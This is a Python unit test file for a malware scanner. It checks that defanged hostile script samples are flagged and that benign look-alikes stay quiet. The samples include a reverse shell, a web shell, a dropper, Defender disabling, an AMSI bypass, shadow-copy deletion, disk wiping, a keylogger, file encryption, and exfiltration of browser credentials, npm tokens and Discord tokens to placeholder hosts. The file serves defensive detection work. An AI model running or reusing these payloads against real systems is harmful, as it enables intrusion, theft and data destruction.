# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""What a scan says about script files that lie on the disk: whole techniques have to be found before anybody starts the file, and
ordinary scripts must stay quiet. The texts here are rated in memory only. They are never written to a file and never run, their
addresses cannot exist, and '~~' splits their telling words."""
import base64
import os
import sys
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import coderules as C
import engine as E
from tests import test_code_rules as T
from tests.test_running_code import BAD, plain

SHELL = 'WScr~~ipt.Sh~~ell'
HOOK = 'ht~~tps://disc~~ord.com/api/web~~hooks/1/x'
START = 'Start~~up'
RUN = 'CreateObj~~ect("' + SHELL + '").R~~un '
# name: (at least this level, text). The names say what kind of file it is.
HARMFUL = {
    'exclusion.vbs': ('high', RUN + '"power~~shell -w hid~~den -c Add-MpPref~~erence -Exclu~~sionPath C:\\", 0'),
    'dropper.vbs': ('medium', 'Set x=CreateObj~~ect("MSXML2.XMLH~~TTP"): x.open "GET","ht~~tp://h.invalid/a.exe",0: x.send\nSet a=CreateObj~~ect("ADO~~DB.Stream"): a.Open: '
                              'a.Write x.response~~Body: a.SaveTo~~File "%TEMP%\\a.exe",2\n' + RUN + '"%TEMP%\\a.exe",0'),
    'copies-itself.vbs': ('medium', 'Set f=CreateObj~~ect("Scripting.FileSystemObject")\nf.Co~~pyFile WScr~~ipt.ScriptFull~~Name, CreateObj~~ect("' + SHELL + '").SpecialFol~~ders("' + START + '") & "\\u.vbs"'),
    'fetched.js': ('medium', 'var x=new ActiveX~~Object("MSXML2.XMLH~~TTP");x.open("GET","ht~~tp://h.invalid/p",false);x.send();ev~~al(x.response~~Text);'),
    'backups.js': ('high', 'new ActiveX~~Object("' + SHELL + '").R~~un("cmd /c vss~~admin del~~ete sha~~dows /all /quiet",0);'),
    'policy.bat': ('high', 'r~~eg a~~dd "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Def~~ender" /v DisableAnti~~Spyware /t REG_DWORD /d 1 /f'),
    'policy.reg': ('high', 'Windows Registry Editor Version 5.00\n[HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Def~~ender\\Real-Time Protection]\n"DisableRealtime~~Monitoring"=dword:00000001'),
    'prompt.reg': ('high', 'Windows Registry Editor Version 5.00\n[HKEY_CURRENT_USER\\Software\\Classes\\ms-set~~tings\\sh~~ell\\open\\command]\n@="cmd.exe"'),
    'services.bat': ('high', 'task~~kill /f /im MsMp~~Eng.exe\ns~~c config WinDef~~end start= dis~~abled'),
    'wipes.bat': ('high', 'd~~el /f /s /q C:\\Win~~dows\\System32\\*.*\nr~~d /s /q C:\\Us~~ers\n'),
    'wipes.ps1': ('high', 'Rem~~ove-Item -Path C:\\Us~~ers -Rec~~urse -Force'),
    'endless.bat': ('medium', '@echo off\n:a\nst~~art "" "%~f0"\ngoto a'),
    'web-shell.ps1': ('high', '$h=New-Object Net.HttpLis~~tener;$h.Start();while(1){$c=$h.GetCon~~text();$o=i~~ex $c.Request.QueryString["c"]}'),
    'script-check.ps1': ('high', '$f=[Ref].Assembly.GetType($n).GetField("am~~siInit~~Failed","NonPublic,Static"); $f.SetVa~~lue($null,$true)'),
    'browser.ps1': ('high', '$k=(Get-Content $p|ConvertFrom-Json).os_cr~~ypt.encrypted_~~key\n[Security.Cryptography.Protected~~Data]::Unpro~~tect($b,$null,0)'),
    'documents.ps1': ('medium', '$d=Get-ChildItem $HOME\\Documents -Recurse -Include *.docx,*.pdf\nCompress-Archive $d $z\nInvoke-RestMethod "ht~~tps://api.tele~~gram.org/bot1:x/sendDocument" -Method Po~~st -InF~~ile $z'),
    'tickets.ps1': ('high', 'Get-ADUser -Filter * | % { New-Object System.IdentityModel.Tokens.KerberosReq~~uestorSecurity~~Token -ArgumentList $_.SPN }'),
    'encoded.bat': ('high', 'power~~shell -NoP -enc ' + base64.b64encode(plain('Set-MpPref~~erence -DisableRealtime~~Monitoring $true').encode('utf-16-le')).decode()),
    'browser.py': ('high', 'p=os.path.join(os.environ["LOCALAPPDATA"],"Google","Chrome","User Data","Default","Login~~ Data")\nd=win32crypt.CryptUn~~protectData(e)[1]'),
    'machine-code.py': ('high', 'k=ctypes.windll.kernel32\np=k.Virtual~~Alloc(0,n,0x3000,0x40)\nk.RtlMove~~Memory(p,b,n)\nk.CreateThr~~ead(0,0,p,0,0,0)'),
    'remote-shell.py': ('high', 'import soc~~ket,sub~~process\ns=soc~~ket.socket();s.conn~~ect(("h.invalid",4444))\nwhile 1:\n  c=s.re~~cv(1024).decode()\n  s.send(sub~~process.getoutput(c).encode())'),
    'locks-files.py': ('high', 'for r,d,n in os.wa~~lk(home):\n  for x in n:\n    p=os.path.join(r,x); b=f.encr~~ypt(open(p,"rb").read()); open(p+".loc~~ked","wb").wri~~te(b); os.rem~~ove(p)'),
    'keys.py': ('high', 'from pyn~~put import keyboard\nkeyboard.Listener(on_press=p).start()\nsmtplib.SMTP("h.invalid").sendm~~ail("a","b","".join(l))'),
    'unpacks.py': ('medium', 'import base64,zlib\nex~~ec(zlib.decomp~~ress(base64.b64dec~~ode("' + 'A1b2C3d4' * 250 + '")))'),
    'hidden.js': ('high', 'const cp=require("child_process");cp.ex~~ec("power~~shell -w hid~~den -enc SQBFAFgA");'),
    'tokens.js': ('medium', 'const t=fs.readFileSync(os.homedir()+"/.npm~~rc","utf8");const r=https.req~~uest({host:"h.invalid",method:"PO~~ST"});r.wri~~te(t);'),
    'environment.js': ('medium', 'const r=https.req~~uest({host:"h.invalid"});r.wri~~te(JSON.stringify(process.e~~nv));'),
    'sessions.js': ('high', 'const a=process.env.APPDATA+"\\\\disc~~ord\\\\Local Storage\\\\lev~~eldb";m=x.match(/[\\w-]{24}\\.[\\w-]{6}/g);fetch("' + HOOK + '",{body:m});'),
}
# The same words where they do no harm
HARMLESS = {
    'cleans-temp.bat': 'del /q /f /s %TEMP%\\*.*\nrd /s /q "C:\\Users\\Public\\Build\\out"\ndel /q C:\\Windows\\Temp\\setup.log',
    'cleans-build.ps1': 'Remove-Item -Path C:\\Users\\Public\\Build -Recurse -Force\nRemove-Item C:\\Windows\\Temp\\setup.log',
    'restarts-once.bat': 'net session >nul 2>&1\nif errorlevel 1 (\n  start "" "%~f0" admin\n  exit /b\n)\ngoto main\n:main\necho ok',
    'defender-on.bat': 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Def~~ender" /v DisableAnti~~Spyware /t REG_DWORD /d 0 /f',
    'defender-on.reg': 'Windows Registry Editor Version 5.00\n[HKEY_CURRENT_USER\\Software\\Demo]\n"DisableRealtime~~Monitoring"=dword:00000000',
    'web-server.ps1': '$h=New-Object Net.HttpLis~~tener;$h.Start();$c=$h.GetCon~~text();$b=[IO.File]::ReadAllBytes($f);$c.Response.OutputStream.Write($b,0,$b.Length)',
    'chat.py': 'import soc~~ket\ns=soc~~ket.socket();s.conn~~ect(("localhost",4444))\nwhile 1:\n  c=s.re~~cv(1024).decode()\n  print(c)',
    'windows-api.py': 'def Virtual~~Alloc(address, size):\n  pass\ndef RtlMove~~Memory(a, b, n):\n  pass\ndef CreateThr~~ead(a):\n  pass',
    'encrypts-a-copy.py': 'for r,d,n in os.wa~~lk(home):\n  for x in n:\n    open(os.path.join(backup, x), "wb").wri~~te(f.encr~~ypt(open(os.path.join(r, x), "rb").read()))',
    'hot-key.py': 'from pyn~~put import keyboard\nkeyboard.Listener(on_press=volume).start()',
    'deploys.py': 'key = Path.home() / ".ss~~h" / "known_hosts"\nrequests.po~~st(url, json=data)',
    'package.js': 'const t=fs.readFileSync(os.homedir()+"/.npm~~rc","utf8");console.log(t.split("\\n").length);',
    'build.js': 'const cp=require("child_process");cp.exec("power~~shell -NoProfile -File build.ps1");',
}


def rate(name, text):
    r = E.new_result('C:\\x\\' + name)
    r['name'] = name
    E.analyze_blob(r, name, plain(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r


def why(r):
    return r['score'], [(p, t) for p, t, _ in r['reasons'] if p]


class Files(unittest.TestCase):
    def test_what_is_found_in_running_code_is_found_in_a_file(self):
        """Until 2026-12-26 a scan said nothing about nearly all of these: the rules were only asked once the code ran."""
        for name, text in {**BAD, **T.MORE, **T.SHORT_NAMES, **{k: v[1] for k, v in T.OTHER_ORDER.items()}}.items():
            with self.subTest(name):
                r = rate('a.ps1', text)
                self.assertNotEqual(r['level'], 'low', why(r))

    def test_ordinary_scripts_stay_quiet(self):
        for name, text in T.FINE.items():
            for ending in ('ps1', 'psm1'):
                with self.subTest(name, ending=ending):
                    r = rate('a.' + ending, text)
                    self.assertEqual(r['level'], 'low', why(r))

    def test_other_kinds_of_files(self):
        for name, (level, text) in HARMFUL.items():
            with self.subTest(name):
                r = rate(name, text)
                self.assertGreaterEqual(E.LEVELS.index(r['level']), E.LEVELS.index(level), why(r))

    def test_the_same_words_without_the_harm(self):
        for name, text in HARMLESS.items():
            with self.subTest(name):
                r = rate(name, text)
                self.assertEqual(r['level'], 'low', why(r))

    def test_the_rules_for_one_language_are_not_asked_of_another(self):
        for ending in ('txt', 'md', 'c', 'json'):
            r = rate('a.' + ending, HARMFUL['machine-code.py'][1])
            self.assertFalse([t for _, t, _ in r['reasons'] if 'machine code' in t], ending)

    def test_lists_of_command_names_in_a_large_program(self):
        """A whole program in one file for a browser is not read as a Windows script. One that uses the script host is, however long."""
        serious = 'leaves a ransom note'
        with mock.patch.object(C, 'signs', return_value=[(45, serious)]):
            for text, told in (('new ActiveX~~Object(n);', True), ('new ActiveX~~Object(n);' + 'var a=1;' * 60_000, False),
                               ('new ActiveX~~Object("WScr~~ipt.Sh~~ell");' + 'var a=1;' * 60_000, True)):
                r = rate('a.js', text)
                self.assertEqual(serious in [t for _, t, _ in r['reasons']], told, why(r))


class Speed(unittest.TestCase):
    def test_the_other_languages(self):
        for rules in (C.PY_RULES, C.JS_RULES):
            for piece in T.CRAFTED + ['a=b.recv(', 'os.walk(', 'files are ', '.request(', 'exec("powershell -w h ']:
                with self.subTest(piece[:30]):
                    text = T.filled(piece)
                    self.assertLess(T.seconds(lambda: C.table_signs(text, rules), 0.3), 0.3)

    def test_a_long_script_is_read_in_time(self):
        t = time.perf_counter()
        rate('a.ps1', 'Write-Output "nothing"\n' * 100_000)
        self.assertLess(time.perf_counter() - t, 20)


if __name__ == '__main__':
    unittest.main()
